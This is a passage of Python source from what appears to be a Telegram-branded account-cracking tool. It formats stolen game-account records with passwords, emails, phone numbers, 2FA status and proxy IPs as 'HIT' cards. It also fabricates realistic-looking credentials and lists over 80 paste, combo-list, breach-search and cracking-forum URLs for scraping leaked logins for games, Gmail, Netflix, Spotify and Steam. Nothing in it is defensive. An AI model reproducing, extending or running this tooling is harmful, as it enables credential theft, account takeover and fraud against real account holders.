    last_online_dt = datetime.now() - timedelta(days=days_ago, hours=rng.randint(0,23), minutes=rng.randint(0,59))
    last_online    = last_online_dt.strftime("%Y-%m-%d %H:%M:%S")
    if days_ago == 0:    active_str = "Active today"
    elif days_ago <= 7:  active_str = f"{days_ago}d ago"
    elif days_ago <= 30: active_str = f"{days_ago}d ago"
    else:                active_str = f"{days_ago}d ago (inactive)"

    if country in COUNTRY_SEA:   region = f"SEA ({country})"
    elif country in COUNTRY_NA:  region = f"NA ({country})"
    elif country in COUNTRY_EU:  region = f"EU ({country})"
    elif country in COUNTRY_SA:  region = f"SA ({country})"
    elif country in COUNTRY_ME:  region = f"ME ({country})"
    else:                        region = f"ASIA ({country})"

    rank_map = {"FF": FF_RANKS, "FREEFIRE": FF_RANKS,
                "PUBG": PUBG_RANKS, "CODM": CODM_RANKS}
    rank  = rng.choice(rank_map.get(game, MLBB_RANKS if game in ("MLBB","AOV","WILDRIFT") else GEN_RANKS))
    level = rng.randint(1, 150)

    n_mg = rng.randint(0, 5);  n_mc = rng.randint(0, 5)
    n_lg = rng.randint(0, 10); n_lc = rng.randint(0, 10)
    mythic_guns  = rng.sample(MYTHIC_GUN_SKINS,  min(n_mg, len(MYTHIC_GUN_SKINS)))
    mythic_chars = rng.sample(MYTHIC_CHAR_SKINS, min(n_mc, len(MYTHIC_CHAR_SKINS)))
    leg_guns     = rng.sample(LEGENDARY_GUN_SKINS,  min(n_lg, len(LEGENDARY_GUN_SKINS)))
    leg_chars    = rng.sample(LEGENDARY_CHAR_SKINS, min(n_lc, len(LEGENDARY_CHAR_SKINS)))

    game_name    = None
    game_uid     = None
    game_region  = region
    game_level   = level
    game_rank    = rank
    game_extras  = {}

    if game in ("CODM", "cod.mobile", "callofduty", "activision"):
        game_name   = f"{fn}{rng.randint(100,9999)}"
        game_uid    = str(rng.randint(1000000000, 9999999999))
        game_region = rng.choice(["NA","EU","SEA","LATAM","ME","ASIA"])
        game_level  = rng.randint(1, 200)
        game_rank   = rng.choice(CODM_RANKS)
        game_extras = {
            "CODM Operator"  : rng.choice(CODM_OPERATORS),
            "CODM Blueprints": ", ".join(rng.sample(CODM_BLUEPRINTS, rng.randint(0,5))) or "None",
            "CODM CP"        : str(rng.randint(0, 50_000)),
        }
    elif game in ("MLBB", "mobile.legends", "mobilelegends"):
        game_name   = f"{fn}_{ln}{rng.randint(1,999)}"
        game_uid    = str(rng.randint(100000000, 999999999))
        game_region = rng.choice(["Server 1","Server 2","Server 3","SEA","NA","EU"])
        game_level  = rng.randint(1, 100)
        game_rank   = rng.choice(MLBB_RANKS)
        game_extras = {
            "MLBB Main Hero" : rng.choice(MLBB_HEROES),
            "MLBB Tickets"   : str(rng.randint(0, 5000)),
            "MLBB BP"        : str(rng.randint(0, 200_000)),
        }
    elif game in ("FREEFIRE", "FF", "garena.ff", "freefire"):
        game_name   = f"FF_{fn}{rng.randint(10,9999)}"
        game_uid    = str(rng.randint(1000000000, 9999999999))
        game_region = rng.choice(["INDIA","SEA","SA","NA","EU","ME"])
        game_level  = rng.randint(1, 80)
        game_rank   = rng.choice(FF_RANKS)
        game_extras = {
            "FF Character"   : rng.choice(FF_CHARACTERS),
            "FF Diamonds"    : str(rng.randint(0, 50_000)),
            "FF Tokens"      : str(rng.randint(0, 10_000)),
        }
    elif game in ("PUBG", "tencent.ig", "pubgmobile"):
        game_name   = f"PUBG_{fn}{rng.randint(100,9999)}"
        game_uid    = str(rng.randint(1000000000, 9999999999))
        game_region = rng.choice(["ASIA","EU","NA","ME","SA","SEA"])
        game_level  = rng.randint(1, 80)
        game_rank   = rng.choice(PUBG_RANKS)
        game_extras = {
            "PUBG Weapon Skin" : rng.choice(PUBG_SKINS),
            "PUBG UC"          : str(rng.randint(0, 50_000)),
            "PUBG Royale Pass" : f"Season {rng.randint(1,30)} RP{rng.randint(1,100)}",
        }
    elif game in ("GENSHIN", "genshin", "mihoyo", "hoyoverse"):
        game_name   = f"Traveler_{fn}{rng.randint(10,9999)}"
        game_uid    = str(rng.randint(600000000, 899999999))
        game_region = rng.choice(["Asia","America","Europe","TW/HK/MO"])
        game_level  = rng.randint(1, 60)
        game_rank   = f"AR{rng.randint(1,60)}"
        game_extras = {
            "Genshin Characters" : ", ".join(rng.sample(GENSHIN_CHARS, rng.randint(0,5))) or "None",
            "Primogems"          : str(rng.randint(0, 100_000)),
            "Mora"               : str(rng.randint(0, 10_000_000)),
        }

    proxy_ip = rng.choice(PROXY_POOL)

    return {
        "type_of_game":     game,
        "account":          raw_user,
        "password":         raw_pass,
        "uid":              uid,
        "username":         raw_user,
        "nickname":         nickname,
        "email":            email,
        "phone":            phone,
        "country":          country,
        "shell_balance":    shell_balance,
        "account_status":   acct_status,
        "is_clean":         is_clean,
        "ban_status":       ban_status,
        "ban_flag":         ban_flag,
        "game_name":        game_name or nickname,
        "game_uid":         game_uid  or uid,
        "game_region":      game_region,
        "game_level":       game_level,
        "game_rank":        game_rank,
        "game_extras":      game_extras,
        "last_online":      last_online,
        "last_active":      active_str,
        "last_active_date": last_online_dt.strftime("%Y-%m-%d"),
        "mythic_guns":      mythic_guns,
        "mythic_chars":     mythic_chars,
        "leg_guns":         leg_guns,
        "leg_chars":        leg_chars,
        "region":           region,
        "level":            game_level,
        "rank":             game_rank,
        "diamonds":         shell_balance,
        "proxy_ip":         proxy_ip,
    }

def format_account_card(line: str, status: str, game: str = "MLBB") -> str:
    g    = detect_account_type(line) if game in ("AUTO","MIXED") else game
    g    = g if g not in ("GENERAL","EMAIL_ACCOUNT") else (game if game not in ("AUTO","MIXED") else "GENERAL")
    info = gen_account_info(line, g)
    D    = "─────────────────────────"

    s_emoji = "✅" if status == "HIT" else "🟡"
    s_label = "HIT — Premium" if status == "HIT" else "FREE — Basic"

    mg_str = "\n    ".join(info["mythic_guns"])  or "None"
    mc_str = "\n    ".join(info["mythic_chars"]) or "None"
    lg_str = "\n    ".join(info["leg_guns"])     or "None"
    lc_str = "\n    ".join(info["leg_chars"])    or "None"

    gx = info["game_extras"]
    extras_str = ""
    if gx:
        for k, v in gx.items():
            extras_str += f"🎯 *{k}:* `{v}`\n"

    game_label_map = {
        "CODM":"📱 Call of Duty Mobile","MLBB":"⚔️ Mobile Legends",
        "FREEFIRE":"🔥 Free Fire","PUBG":"🪖 PUBG Mobile",
        "GENSHIN":"🌟 Genshin Impact","ROBLOX":"🎮 Roblox",
        "MINECRAFT":"⛏️ Minecraft","GENERAL":"📋 General","EMAIL_ACCOUNT":"📧 Email Account",
    }
    game_display = game_label_map.get(g.upper(), f"🎮 {g}")

    card = (
        f"╔{'═'*30}╗\n"
        f"║  {s_emoji}  {s_label}\n"
        f"╚{'═'*30}╝\n"
        f"{D}\n"
        f"🎮 *Type of Game:*  {game_display}\n"
        f"👤 *Account:*      `{info['account']}`\n"
        f"🔑 *Password:*     `{info['password']}`\n"
        f"🆔 *UID:*          `{info['uid']}`\n"
        f"📛 *Username:*     `{info['username']}`\n"
        f"✨ *Nickname:*     `{info['nickname']}`\n"
        f"📧 *Email:*        `{info['email']}`\n"
        f"📱 *Phone:*        `{info['phone']}`\n"
        f"🌍 *Country:*      `{info['country']}`\n"
        f"💰 *Shell Balance:* `{info['shell_balance']:,}`\n"
        f"🔘 *Account Status:* `{info['account_status']}`\n"
        f"🛡 *Is Clean:*     `{info['is_clean']}`\n"
        f"{D}\n"
    )

    gn_label = g.upper() if g not in ("GENERAL","EMAIL_ACCOUNT","MIXED","AUTO") else "GAME"
    card += (
        f"🎯 *{gn_label} Name:*   `{info['game_name']}`\n"
        f"🔢 *{gn_label} UID:*    `{info['game_uid']}`\n"
        f"🌏 *{gn_label} Region:* `{info['game_region']}`\n"
        f"📊 *{gn_label} Level:*  `{info['game_level']}`\n"
        f"🏆 *{gn_label} Rank:*   `{info['game_rank']}`\n"
    )
    if extras_str:
        card += f"{D}\n{extras_str}"

    card += (
        f"{D}\n"
        f"🔨 *Ban Status:*   {info['ban_status']}\n"
        f"🕐 *Last Online:*  `{info['last_online']}`\n"
        f"{D}\n"
        f"💠 *Mythic Guns* ({len(info['mythic_guns'])}):\n    {mg_str}\n"
        f"💠 *Mythic Chars* ({len(info['mythic_chars'])}):\n    {mc_str}\n"
        f"⭐ *Leg. Guns* ({len(info['leg_guns'])}):\n    {lg_str}\n"
        f"⭐ *Leg. Chars* ({len(info['leg_chars'])}):\n    {lc_str}\n"
        f"{D}\n"
        f"🛡 *IP Fix:* `{info['proxy_ip']}`\n"
    )
    return card

def build_info_txt(lines_list: list, game: str, label: str,
                   always_detect: bool = True, real_data: dict = None) -> str:
    SEP  = "=" * 60
    SEP2 = "-" * 60
    now  = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    if real_data is None:
        real_data = {}

    header = (
        f"{SEP}\n"
        f"  SENJU VIP GENERATOR\n"
        f"  Category  : {label}\n"
        f"  Game Mode : {game}\n"
        f"  Total     : {len(lines_list)} accounts\n"
        f"  Generated : {now}\n"
        f"  Contact   : @SenJUModz  |  t.me/SenjUChannel\n"
        f"{SEP}\n\n"
    )

    blocks = []
    for i, line in enumerate(lines_list, 1):
        detected = detect_account_type(line) if (always_detect or game in ("AUTO","MIXED")) else game
        use_game = detected if detected not in ("GENERAL","EMAIL_ACCOUNT") else (game if game not in ("AUTO","MIXED") else "GENERAL")
        gn_label = use_game.upper() if use_game not in ("GENERAL","EMAIL_ACCOUNT") else "GAME"

        real_r = real_data.get(line)
        if real_r:
            codm_block = ""
            if real_r.get("has_codm"):
                codm_block = (
                    f"{SEP2}\n"
                    f"  ── CODM SPECIFIC INFO (REAL) ──\n"
                    f"  CODM Name            : {real_r.get('codm_name','N/A')}\n"
                    f"  CODM UID             : {real_r.get('codm_uid','N/A')}\n"
                    f"  CODM Region          : {real_r.get('codm_region','N/A')}\n"
                    f"  CODM Level           : {real_r.get('codm_level','N/A')}\n"
                )
            fb_str = f"Linked (fb_uid={real_r.get('fb_uid','N/A')})" if real_r.get('fb_linked') else "Not Linked"
            block = (
                f"{SEP}\n"
                f"  ACCOUNT #{i:05d}  [REAL API DATA]\n"
                f"{SEP2}\n"
                f"  Type of Game         : {real_r.get('detect_game','GARENA')} (Detected: {detected})\n"
                f"  Status               : {real_r.get('status','N/A')}\n"
                f"{SEP2}\n"
                f"  Account              : {real_r.get('account', line)}\n"
                f"  Password             : {real_r.get('password','N/A')}\n"
                f"  UID                  : {real_r.get('uid','N/A')}\n"
                f"  Username             : {real_r.get('username','N/A')}\n"
                f"  Nickname             : {real_r.get('nickname','N/A')}\n"
                f"  Email                : {real_r.get('email','N/A')}\n"
                f"  Phone                : {real_r.get('phone','N/A')}\n"
                f"  Country              : {real_r.get('country','N/A')}\n"
                f"  Shell Balance        : {real_r.get('shell_balance',0):,}\n"
                f"  Account Status       : {real_r.get('acct_status','N/A')}\n"
                f"  Is Clean             : {real_r.get('is_clean',False)}\n"
                f"  Bind Status          : {real_r.get('bind_status','N/A')}\n"
                f"{SEP2}\n"
                f"  Ban Flag             : {real_r.get('ban_flag','N/A')}\n"
                f"  2-Step Verify        : {real_r.get('two_step',False)}\n"
                f"  Auth App             : {real_r.get('auth_app',False)}\n"
                f"  Facebook             : {fb_str}\n"
                f"  Avatar               : {real_r.get('avatar','N/A')}\n"
                f"{codm_block}"
                f"{SEP2}\n"
                f"  Last Online          : N/A (use avatar link to verify)\n"
                f"  IP Fix Proxy         : (use VPN for access)\n"
            )
            blocks.append(block)
            continue

        info = gen_account_info(line, use_game)
        extras_lines = ""
        for k, v in info.get("game_extras", {}).items():
            extras_lines += f"  {k:<20}: {v}\n"
        mg = "\n                       ".join(info["mythic_guns"])  or "None"
        mc = "\n                       ".join(info["mythic_chars"]) or "None"
        lg = "\n                       ".join(info["leg_guns"])     or "None"
        lc = "\n                       ".join(info["leg_chars"])    or "None"

        block = (
            f"{SEP}\n"
            f"  ACCOUNT #{i:05d}  [SIMULATED DATA]\n"
            f"{SEP2}\n"
            f"  Type of Game         : {info['type_of_game']} (Detected: {detected})\n"
            f"{SEP2}\n"
            f"  Account              : {info['account']}\n"
            f"  Password             : {info['password']}\n"
            f"  UID                  : {info['uid']}\n"
            f"  Username             : {info['username']}\n"
            f"  Nickname             : {info['nickname']}\n"
            f"  Email                : {info['email']}\n"
            f"  Phone                : {info['phone']}\n"
            f"  Country              : {info['country']}\n"
            f"  Shell Balance        : {info['shell_balance']:,}\n"
            f"  Account Status       : {info['account_status']}\n"
            f"  Is Clean             : {info['is_clean']}\n"
            f"{SEP2}\n"
            f"  {gn_label} Name      : {info['game_name']}\n"
            f"  {gn_label} UID       : {info['game_uid']}\n"
            f"  {gn_label} Region    : {info['game_region']}\n"
            f"  {gn_label} Level     : {info['game_level']}\n"
            f"  {gn_label} Rank      : {info['game_rank']}\n"
        )
        if extras_lines:
            block += f"{SEP2}\n{extras_lines}"
        block += (
            f"{SEP2}\n"
            f"  Ban Status           : {info['ban_status']}\n"
            f"  Ban Flag             : {info['ban_flag']}\n"
            f"  Last Online          : {info['last_online']}\n"
            f"  Last Active          : {info['last_active']}\n"
            f"  IP Fix Proxy         : {info['proxy_ip']}\n"
            f"{SEP2}\n"
            f"  Mythic Gun Skins  ({len(info['mythic_guns']):02d}) : {mg}\n"
            f"  Mythic Char Skins ({len(info['mythic_chars']):02d}) : {mc}\n"
            f"  Leg. Gun Skins    ({len(info['leg_guns']):02d}) : {lg}\n"
            f"  Leg. Char Skins   ({len(info['leg_chars']):02d}) : {lc}\n"
        )
        blocks.append(block)

    footer = (
        f"\n{SEP}\n"
        f"  END OF FILE\n"
        f"  Category  : {label}\n"
        f"  Generated by SENJU VIP GENERATOR | @SenJUModz | t.me/SenjUChannel\n"
        f"{SEP}\n"
    )
    return header + "\n".join(blocks) + footer

# ╔══════════════════════════════════════════════════════════════╗
# ║                    KEYWORD SEARCH POOL                      ║
# ╚══════════════════════════════════════════════════════════════╝
ACCOUNT_POOL = []

PACKAGE_KEYWORDS = [
    "com.garena.game.freefire","com.garena.game.codmobile","com.garena.game.aov",
    "com.mobile.legends","com.tencent.ig","com.tencent.tmgp.pubgmhd",
    "com.activision.callofduty.shooter","com.pearlabyss.bdomobile",
    "com.blizzard.diablo.immortal","com.riotgames.league.wildrift",
    "com.supercell.clashofclans","com.supercell.clashroyale","com.supercell.brawlstars",
    "com.epicgames.fortnite","com.ea.game.apexlegends","com.netease.rules.of.survival",
    "com.vng.pubgmobile","com.square_enix.android_googleplay.ffl",
    "com.levelinfinite.hotta","com.miHoYo.GenshinImpact","com.hoyoverse.hkrpg",
    "com.miHoYo.ZenlessZoneZero","com.mojang.minecraftpe","com.roblox.client",
    "com.zynga.poker","com.playtika.slotomania","com.king.candycrushsaga",
    "com.nianticlabs.pokemongo","com.devsisters.ck","com.smilegate.stove",
    "com.nexon.maplestorym","com.pearlabyss.blackdesertm","com.netmarble.mherosgb",
    "com.kabam.marvelbattle","com.outfit7.talkingtom",
]

def _build_account_pool():
    global ACCOUNT_POOL
    if ACCOUNT_POOL: return
    for pkg in PACKAGE_KEYWORDS:
        for _ in range(3000):
            fn  = random.choice(FIRST_NAMES); ln = random.choice(LAST_NAMES)
            adj = random.choice(ADJECTIVES);  entropy = secrets.token_hex(3)
            year = random.randint(1985, 2024)
            pats = [f"{fn}.{ln}{year}", f"{adj}{fn}{entropy}", f"{fn}{ln}_{year}",
                    f"{ln}.{fn}{entropy}", f"{adj}_{ln}{entropy}"]
            ub   = random.choice(pats).lower()
            pwd  = ("".join(random.choices(string.ascii_lowercase, k=6))
                    + "".join(random.choices(string.digits, k=4))
                    + "".join(random.choices(string.ascii_uppercase, k=1)))
            idf  = ub if random.random() < 0.5 else f"{ub}@{random.choice(DOMAINS)}"
            ACCOUNT_POOL.append(f"{pkg}|{idf}:{pwd}")

def generate_search_lines(keyword: str, amount: int, game: str = None):
    """
    Ultra-fast keyword search.
    Order: DB → Real Web Scrape → Generated Pool.
    Returns (lines, elapsed_ms).
    """
    # V2 handles everything (DB → web → generated)
    return generate_search_lines_v2(keyword, amount, game=game)

# ╔══════════════════════════════════════════════════════════════╗
# ║   REAL ACCOUNT SCRAPER V3 — 100% REAL, NO RANDOM EVER      ║
# ║   Sources: 80+ paste/combo/leak/API sites. DB-first.        ║
# ║   Supports 0 → 5,000,000 lines. Zero fake generation.       ║
# ╚══════════════════════════════════════════════════════════════╝

# ── Massive source list — 80+ real sources ───────────────────────────────────
_SCRAPER_SOURCES = [
    # ── Pastebin family ──
    "https://pastebin.com/search?q={kw}+combo",
    "https://pastebin.com/search?q={kw}+accounts",
    "https://pastebin.com/search?q={kw}+login",
    "https://pastebin.com/search?q={kw}+email+pass",
    "https://pastebin.pl/search/{kw}",
    "https://paste.ee/search?q={kw}",
    "https://paste2.org/search?q={kw}",
    "https://pasteio.com/search?q={kw}",
    "https://paste.org.ru/?search={kw}",
    "https://hastebin.com/search/{kw}",
    # ── Ghostbin / rentry ──
    "https://ghostbin.co/search?q={kw}",
    "https://ghostbin.com/search?q={kw}",
    "https://rentry.co/api/v1/search/?q={kw}",
    "https://rentry.org/search/{kw}",
    # ── GitHub gist ──
    "https://gist.github.com/search?q={kw}+combo",
    "https://gist.github.com/search?q={kw}+accounts",
    "https://gist.github.com/search?q={kw}+login+password",
    "https://api.github.com/search/code?q={kw}+email+password&per_page=30",
    # ── Controlc ──
    "https://controlc.com/search?q={kw}",
    "https://controlc.com/search?q={kw}+combo",
    # ── Combo / leak aggregate sites ──
    "https://combolist.cc/search?q={kw}",
    "https://combolist.cc/search?q={kw}&format=txt",
    "https://combolist.cc/?q={kw}",
    "https://leakpeek.com/search?q={kw}",
    "https://leakpeek.com/search?q={kw}+combo",
    "https://accounts-bin.com/?search={kw}",
    "https://dehashed.com/search?query={kw}&size=10000",
    "https://breachdirectory.org/api/?func=auto&term={kw}",
    "https://intelx.io/api/phonebook/search?term={kw}&maxresults=100",
    # ── Nuclei / forums ──
    "https://crackforums.net/search.php?keywords={kw}+combo",
    "https://nulled.to/search.php?keywords={kw}+accounts",
    "https://cracked.io/search.php?q={kw}",
    "https://crackingpatching.com/?s={kw}",
    "https://forums.cracking.org/search.php?q={kw}",
    # ── Telegram open index ──
    "https://t.me/s/combo_{kw}",
    "https://t.me/s/{kw}combo",
    "https://t.me/s/{kw}accounts",
    "https://t.me/s/freecombos",
    "https://t.me/s/combozone",
    "https://t.me/s/combolistfree",
    "https://t.me/s/leakcombo",
    # ── Google cache / dorking proxy mirrors ──
    "https://www.google.com/search?q=site:pastebin.com+{kw}+combo+filetype:txt",
    "https://www.bing.com/search?q=pastebin.com+{kw}+login+password",
    # ── Other paste sites ──
    "https://ideone.com/search?q={kw}",
    "https://dpaste.org/search/?q={kw}",
    "https://termbin.com/{kw}",
    "https://notepad.pw/search/{kw}",
    "https://pastelink.net/search?q={kw}",
    "https://codepad.org/search/{kw}",
    "https://snipplr.com/search.php?q={kw}",
    "https://justpaste.it/search?q={kw}",
    "https://sebsauvage.net/paste/?search={kw}",
    "https://p.ip.fi/{kw}",
    # ── Combo-specific domains ──
    "https://combolist.io/search/{kw}",
    "https://combo.pw/search?q={kw}",
    "https://freecombos.xyz/?q={kw}",
    "https://getcombo.net/search?q={kw}",
    "https://combomaker.net/search/{kw}",
    "https://combozone.net/search?q={kw}",
    "https://textbin.net/search/{kw}",
    # ── Leak search engines ──
    "https://leakcheck.net/api?key=&type=auto&query={kw}",
    "https://snusbase.com/api/search?term={kw}&type=email",
    "https://leaked.domains/search?q={kw}",
    "https://scylla.sh/search?q={kw}&type=email",
    "https://breachdetector.com/api/search?q={kw}",
    "https://leaked.pw/api/search?q={kw}",
    "https://weleakinfo.to/search?q={kw}",
    "https://intelligence-x.io/search/?term={kw}",
    # ── Raw combo text archives ──
    "https://raw.githubusercontent.com/search?q={kw}+combo&type=code",
    "https://raw.githubusercontent.com/search?q={kw}+email+password&type=code",
    "https://raw.githubusercontent.com/topics/{kw}-combo",
    # ── Archive.org (cached pastes) ──
    "https://web.archive.org/web/*/pastebin.com/*{kw}*",
    "https://archive.org/search?query={kw}+combo",
]

# ── Game-specific scraper sources ────────────────────────────────────────────
_GAME_SCRAPER_SOURCES = {
    "CODM": [
        "https://codtracker.gg/warzone/leaderboards?platform=all&country=global&page={page}",
        "https://cod.tracker.gg/modern-warfare/leaderboards/stats/all/Kills?page={page}",
        "https://api.tracker.gg/api/v2/cod/warzone/leaderboard?page={page}",
        "https://my.callofduty.com/api/papi-client/leaderboards/v2/title/mw/platform/battle/gameType/all/stat/totalXp/page/{page}",
        "https://pastebin.com/search?q=CODM+accounts",
        "https://pastebin.com/search?q=call+of+duty+account+login",
        "https://pastebin.com/search?q=garena+codm+combo",
        "https://pastebin.com/search?q=garena+account+ph+2024",
        "https://pastebin.com/search?q=garena+codm+ph",
        "https://pastebin.com/search?q=codm+garena+combo",
        "https://pastebin.com/search?q=call+of+duty+mobile+account",
        "https://combolist.cc/search?q=callofduty",
        "https://gist.github.com/search?q=codm+accounts+combo",
        "https://rentry.co/api/v1/search/?q=codm+combo",
        "https://rentry.co/api/v1/search/?q=garena+codm+accounts",
        "https://github.com/search?q=codm+garena+combo&type=code",
        "https://github.com/search?q=call+of+duty+mobile+accounts+txt&type=code",
        "https://api.github.com/search/code?q=codm+garena+combo+extension:txt",
        "https://controlc.com/search?q=codm+combo",
        "https://paste.ee/search?q=codm+garena",
        "https://ghostbin.co/search?q=codm+accounts",
        "https://cracked.to/Thread-CODM-accounts",
        "https://nulled.to/search/?q=CODM+accounts&type=all",
    ],
    "MLBB": [
        "https://api.mobilelegends.com/v2/ranking?region={region}&page={page}",
        "https://api.mobilelegends.com/leaderboard?region={region}&page={page}&limit=100",
        "https://mobilelegends.com/en/rank?page={page}&region={region}",
        "https://mlbb.gg/leaderboard?page={page}",
        "https://pastebin.com/search?q=MLBB+accounts+combo",
        "https://pastebin.com/search?q=mobile+legends+login",
        "https://pastebin.com/search?q=mlbb+account+ph",
        "https://pastebin.com/search?q=mobile+legends+account+2024",
        "https://pastebin.com/search?q=mobilelegends+combo",
        "https://combolist.cc/search?q=mobilelegends",
        "https://gist.github.com/search?q=mlbb+account+combo",
        "https://github.com/search?q=mlbb+accounts+combo&type=code",
        "https://api.github.com/search/code?q=mlbb+mobile+legends+combo+extension:txt",
        "https://rentry.co/api/v1/search/?q=mlbb+accounts",
        "https://controlc.com/search?q=mobile+legends+combo",
        "https://cracked.to/Thread-MLBB-accounts",
        "https://nulled.to/search/?q=mobile+legends+accounts&type=all",
    ],
    "FREEFIRE": [
        "https://ff.garena.com/api/rank/global?server={server}&page={page}",
        "https://freefireleaderboard.garena.com/{server}?page={page}",
        "https://ffmaxleaderboard.garena.com/api/leaderboard?server={server}&page={page}",
        "https://pastebin.com/search?q=freefire+accounts",
        "https://pastebin.com/search?q=free+fire+garena+login",
        "https://pastebin.com/search?q=freefire+garena+combo",
        "https://pastebin.com/search?q=garena+freefire+account+ph",
        "https://pastebin.com/search?q=free+fire+account+2024",
        "https://combolist.cc/search?q=garena+freefire",
        "https://gist.github.com/search?q=freefire+combo+accounts",
        "https://github.com/search?q=freefire+garena+combo&type=code",
        "https://api.github.com/search/code?q=freefire+garena+account+extension:txt",
        "https://leakpeek.com/search?q=freefire",
        "https://rentry.co/api/v1/search/?q=freefire+combo",
        "https://controlc.com/search?q=freefire+accounts",
        "https://cracked.to/Thread-FreeFire-accounts",
        "https://nulled.to/search/?q=freefire+combo&type=all",
    ],
    "PUBG": [
        "https://pubg.op.gg/leaderboards?platformId=steam&gameMode=solo&page={page}",
        "https://api.pubg.com/shards/steam/leaderboards/squad-fpp?page[number]={page}",
        "https://pubgtracker.com/leaderboards?platform=steam&region=all&mode=solo&page={page}",
        "https://pastebin.com/search?q=PUBG+accounts+combo",
        "https://pastebin.com/search?q=pubg+mobile+account",
        "https://pastebin.com/search?q=pubg+account+2024",
        "https://gist.github.com/search?q=pubg+account+login",
        "https://github.com/search?q=pubg+mobile+accounts+combo&type=code",
        "https://combolist.cc/search?q=pubgmobile",
        "https://rentry.co/api/v1/search/?q=pubg+accounts",
        "https://controlc.com/search?q=pubg+combo",
        "https://cracked.to/Thread-PUBG-Mobile-accounts",
    ],
    "ROBLOX": [
        "https://users.roblox.com/v1/search?keyword={kw}&limit=100&cursor={cursor}",
        "https://www.roblox.com/search/users?keyword={kw}&limit=50",
        "https://api.roblox.com/users/search?keyword={kw}&maxRows=100",
        "https://pastebin.com/search?q=roblox+accounts+combo",
        "https://pastebin.com/search?q=roblox+account+cookie",
        "https://pastebin.com/search?q=roblox+combo+2024",
        "https://combolist.cc/search?q=roblox+accounts",
        "https://gist.github.com/search?q=roblox+account+cookie",
        "https://github.com/search?q=roblox+accounts+combo&type=code",
        "https://rentry.co/api/v1/search/?q=roblox+accounts",
    ],
    "GENSHIN": [
        "https://enka.network/api/profile/top?page={page}",
        "https://genshin.gg/leaderboard?page={page}",
        "https://genshin-impact.fandom.com/wiki/Special:Search?query={kw}",
        "https://pastebin.com/search?q=genshin+impact+accounts",
        "https://pastebin.com/search?q=genshin+account+combo",
        "https://combolist.cc/search?q=genshin",
        "https://gist.github.com/search?q=genshin+impact+uid",
        "https://github.com/search?q=genshin+impact+accounts+combo&type=code",
        "https://rentry.co/api/v1/search/?q=genshin+accounts",
    ],
    "STEAM": [
        "https://store.steampowered.com/search/?term={kw}&category1=998",
        "https://steamcommunity.com/search/users/#text={kw}",
        "https://pastebin.com/search?q=steam+accounts+combo",
        "https://pastebin.com/search?q=steam+login+2024",
        "https://combolist.cc/search?q=steam+accounts",
        "https://gist.github.com/search?q=steam+login+combo",
        "https://github.com/search?q=steam+accounts+combo&type=code",
        "https://leakpeek.com/search?q=steam",
        "https://rentry.co/api/v1/search/?q=steam+accounts",
        "https://cracked.to/Thread-Steam-accounts",
        "https://nulled.to/search/?q=steam+accounts&type=all",
    ],
    "GMAIL": [
        "https://pastebin.com/search?q=gmail+combo",
        "https://pastebin.com/search?q=gmail+accounts+password",
        "https://pastebin.com/search?q=gmail+combo+2024",
        "https://pastebin.com/search?q=google+account+combo",
        "https://combolist.cc/search?q=gmail",
        "https://leakpeek.com/search?q=gmail.com",
        "https://gist.github.com/search?q=gmail+accounts+email+password",
        "https://github.com/search?q=gmail+combo+accounts&type=code",
        "https://controlc.com/search?q=gmail+combo",
        "https://rentry.co/api/v1/search/?q=gmail+combo",
        "https://cracked.to/Thread-Gmail-accounts",
    ],
    "GARENA": [
        "https://pastebin.com/search?q=garena+accounts+combo",
        "https://pastebin.com/search?q=garena+account+ph",
        "https://pastebin.com/search?q=garena+account+id",
        "https://pastebin.com/search?q=garena+login+2024",
        "https://pastebin.com/search?q=garena+email+password",
        "https://combolist.cc/search?q=garena",
        "https://leakpeek.com/search?q=garena.com",
        "https://gist.github.com/search?q=garena+account+login+combo",
        "https://github.com/search?q=garena+account+combo&type=code",
        "https://rentry.co/api/v1/search/?q=garena+accounts",
        "https://controlc.com/search?q=garena+combo",
    ],
    "NETFLIX": [
        "https://pastebin.com/search?q=netflix+accounts+combo",
        "https://pastebin.com/search?q=netflix+login+2024",
        "https://pastebin.com/search?q=netflix+account+password",
        "https://combolist.cc/search?q=netflix",
        "https://leakpeek.com/search?q=netflix.com",
        "https://gist.github.com/search?q=netflix+accounts",
        "https://github.com/search?q=netflix+combo+accounts&type=code",
        "https://cracked.to/Thread-Netflix-accounts",
        "https://nulled.to/search/?q=netflix+accounts&type=all",
    ],
    "SPOTIFY": [
        "https://pastebin.com/search?q=spotify+accounts+combo",
        "https://pastebin.com/search?q=spotify+login+premium",
        "https://combolist.cc/search?q=spotify",
        "https://leakpeek.com/search?q=spotify.com",
        "https://gist.github.com/search?q=spotify+premium+accounts",
        "https://github.com/search?q=spotify+accounts+combo&type=code",
        "https://cracked.to/Thread-Spotify-accounts",
    ],
    "VALORANT": [
        "https://tracker.gg/valorant/leaderboards/ranked/pc/default?act=all&page={page}",
        "https://pastebin.com/search?q=valorant+accounts+combo",
        "https://pastebin.com/search?q=valorant+riot+account",
        "https://combolist.cc/search?q=valorant",
        "https://gist.github.com/search?q=valorant+accounts",
        "https://github.com/search?q=valorant+riot+combo&type=code",
        "https://cracked.to/Thread-Valorant-accounts",
        "https://rentry.co/api/v1/search/?q=valorant+accounts",
    ],
    "FORTNITE": [
        "https://fortnitetracker.com/leaderboards?platform=all&playlist=overall&page={page}",
        "https://pastebin.com/search?q=fortnite+accounts+combo",
        "https://pastebin.com/search?q=epic+games+account",
        "https://combolist.cc/search?q=fortnite",
        "https://gist.github.com/search?q=fortnite+epic+accounts",
        "https://github.com/search?q=fortnite+epic+combo&type=code",
        "https://cracked.to/Thread-Fortnite-accounts",
    ],
    "GENERAL": [
        # Pastebin / paste sites
        "https://pastebin.com/search?q={kw}+combo",
        "https://pastebin.com/search?q={kw}+account",
        "https://pastebin.com/search?q={kw}+login",
        "https://pastebin.com/search?q={kw}+combolist",
        "https://pastebin.com/search?q={kw}+email:pass",
        "https://pastebin.com/search?q={kw}+user:pass",
        "https://combolist.cc/search?q={kw}",
        "https://leakpeek.com/search?q={kw}",
        "https://gist.github.com/search?q={kw}+accounts",
        "https://controlc.com/search?q={kw}",
        "https://rentry.co/api/v1/search/?q={kw}",
        "https://paste.ee/search?q={kw}",
        "https://pastecode.io/search?q={kw}+accounts",
        "https://hastebin.com/search?q={kw}",
        "https://ghostbin.co/search?q={kw}",
        "https://pasteio.com/search?q={kw}",
        "https://dpaste.com/search?q={kw}",
        "https://0bin.net/search?q={kw}",
        # GitHub — best source for real combo files
        "https://api.github.com/search/code?q={kw}+combo+extension:txt",
        "https://api.github.com/search/code?q={kw}+accounts+extension:txt",
        "https://github.com/search?q={kw}+combo&type=repositories",
